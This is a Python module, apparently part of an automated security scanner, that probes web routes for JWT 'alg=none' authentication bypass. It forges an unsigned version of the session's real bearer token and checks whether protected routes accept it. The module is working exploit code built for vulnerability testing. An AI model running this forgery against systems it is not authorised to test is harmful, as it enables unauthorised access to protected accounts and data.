"""JWT / auth bypass. Forges an `alg: none` version of the session's real bearer token (strips the
signature) and tries it on a route that otherwise rejects unauthenticated requests. Needs a bearer
`.secagent.yml` `auth:` block (see auth.py); with no real token to deform there is nothing to forge, so the
probe is skipped.
shortcut: alg=none forgery only, the classic case; cracking a weak HMAC secret or confusing RS256/HS256 is a
different attack and not attempted here.
"""
import base64
import json

import httpx

from . import base as pb
from ..routes import PATH_PARAM as PLACEHOLDER

NAME, LABEL = "jwt", "JWT / auth bypass (alg=none)"
PAYLOADS = [None]  # no payload: the attack is a forged header, not a param value


def _b64(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def _forge(base: str):
    """None-algorithm forgery of the real bearer token secagent logged in with. Returns {header: value} or
    None if there is no bearer token (cookie auth, or no `auth:` block at all) to deform."""
    for name, value in pb._AUTH.get(base, {}).get("headers", {}).items():
        scheme, _, tok = value.partition(" ")
        parts = tok.split(".")
        if scheme.lower() != "bearer" or len(parts) != 3:
            continue
        try:
            header = json.loads(base64.urlsafe_b64decode(parts[0] + "=="))
        except (ValueError, json.JSONDecodeError):
            continue
        header["alg"] = "none"
        return {name: f"{scheme} {_b64(json.dumps(header).encode())}.{parts[1]}."}
    return None


def _fill(route: str) -> str:
    return PLACEHOLDER.sub("1", route)


def _check(base, route, method):
    """None if there is no token to forge, else (unauthenticated response, forged-token response)."""
    forged = _forge(base)
    if not forged:
        return None
    path = base + _fill(route)
    return httpx.request(method, path, timeout=5), httpx.request(method, path, headers=forged, timeout=5)


def make_exploit(route, param, payload=None, legit=None, cfg=None, ctx=None):
    return pb.with_ctx({"playbook": NAME, "route": route, "param": param, "payload": None, "legit": None}, ctx)


def probe(base, route, param, cfg=None, ctx=None) -> str:
    c = pb.ctx_of(ctx or {})
    try:
        r = _check(base, route, c["method"])
        if r is None:
            return "skipped"
        unauth, forged = r
        return "candidate" if unauth.status_code in (401, 403) and forged.status_code < 400 else "clean"
    except httpx.HTTPError:
        return "skipped"


def replay(base, exploit, cfg=None) -> dict:
    c = pb.ctx_of(exploit)
    r = _check(base, exploit["route"], c["method"])
    if r is None:
        return {"exploited": False, "legit_ok": True, "summary": "no bearer token to forge"}
    unauth, forged = r
    real = pb._AUTH.get(base, {}).get("headers", {})
    legit = httpx.request(c["method"], base + _fill(exploit["route"]), headers=real, timeout=5)
    exploited = unauth.status_code in (401, 403) and forged.status_code < 400
    return {"exploited": exploited, "legit_ok": legit.status_code < 400,
            "summary": f"unauthenticated={unauth.status_code}, forged alg=none token={forged.status_code}, "
                       f"real token={legit.status_code}"}
